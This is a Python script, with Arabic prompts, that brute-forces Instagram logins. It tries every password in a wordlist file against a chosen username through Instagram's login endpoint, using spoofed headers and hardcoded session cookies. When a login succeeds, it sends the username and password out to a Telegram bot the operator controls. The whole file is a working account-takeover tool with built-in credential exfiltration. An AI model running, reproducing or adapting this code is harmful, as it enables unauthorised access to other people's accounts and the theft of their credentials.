import requests
import random
from user_agent import generate_user_agent
import pyfiglet
Z = '\033[1;31m' #احمر
X = '\033[1;33m' #اصفر
Z1 = '\033[2;31m' #احمر ثاني
F = '\033[2;32m' #اخضر
A = '\033[2;34m'#ازرق
C = '\033[2;35m' #وردي
B = '\033[2;36m'#سمائي
Y = '\033[1;34m' #ازرق فاتح
logo = pyfiglet.figlet_format(' * heros *')
ID = input('inter id : ')
token = input('inter token :')
r = requests.Session()
file = ('pass.txt')
rfile = open(file, 'r')
us = input('- اسم اليوزر الي تريد تخمن عليه: ')
while True:
 username = us
 password = rfile.readline().split('\n')[0]
 url = 'https://www.instagram.com/accounts/login/ajax/'
 headers = {'accept':'*/*',
         'accept-encoding':'gzip,deflate,br',
         'accept-language':'en-US,en;q=0.9,ar;q=0.8',
         'content-length':'269',
         'content-type':'application/x-www-form-urlencoded',
         'cookie':'ig_did=77A45489-9A4C-43AD-9CA7-FA3FAB22FE24;ig_nrcb=1;csrftoken=VOPH7fUUOP85ChEViZkd2PhLkUQoP8P8;mid=YGwlfgALAAEryeSgDseYghX2LAC-',
         'origin':'https://www.instagram.com',
         'referer':'https://www.instagram.com/',
         'sec-fetch-dest':'empty',
         'sec-fetch-mode':'cors',
         'sec-fetch-site':'same-origin',
         'user-agent':generate_user_agent(),
         'x-csrftoken':'VOPH7fUUOP85ChEViZkd2PhLkUQoP8P8',
         'x-ig-app-id':'936619743392459',
         'x-ig-www-claim':'0',
         'x-instagram-ajax':'8a8118fa7d40',
         'x-requested-with':'XMLHttpRequest'}
 data = {'username':username,
         'enc_password':'#PWD_INSTAGRAM_BROWSER:0:1589682409:{}'.format(password),
         'queryParams':'{}',
         'optIntoOneTap':'false'}
 req_login = r.post(url, headers=headers, data=data, proxies=None)
 if 'userId' in req_login.text:
  print(F+'User name : '+username)
  print(F+'Password : '+password)
  tlg = (f'''https://api.telegram.org/bot{token}/sendMessage?chat_id={ID}&text= • ها حب هذا اليوزر والحساب الي تخمن عليهن
\n- يوزر➪ {username} ✓\n- باسوورد ➪ {password}''')
  i = requests.post(tlg)
  break
 else:
  print(Z+'Error: '+password)
  print(X+'_ '*10)